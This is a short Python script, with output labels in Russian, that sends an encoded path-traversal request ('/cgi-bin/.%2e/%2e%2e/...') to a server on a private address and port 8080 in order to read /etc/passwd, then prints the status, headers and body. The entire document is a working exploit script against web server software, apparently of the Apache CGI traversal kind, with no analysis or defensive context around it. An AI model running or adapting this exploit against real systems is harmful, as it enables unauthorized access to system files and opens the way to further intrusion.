import http.client

HOST = "192.168.1.97"
PORT = 8080
PATH = "/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd"

conn = http.client.HTTPConnection(HOST, PORT)
try:
    
    conn.request("GET", PATH)
    resp = conn.getresponse()
    body = resp.read().decode(errors="replace")

    print(f"=== Статус: {resp.status} {resp.reason} ===")
    
    print("\n=== Заголовки ответа ===")
    for name, value in resp.getheaders():
        print(f"{name}: {value}")
    
    print("\n=== Тело ответа ===")
    print(body)

except Exception as e:
    print(f"[!] Ошибка соединения: {e}")
finally:
    conn.close()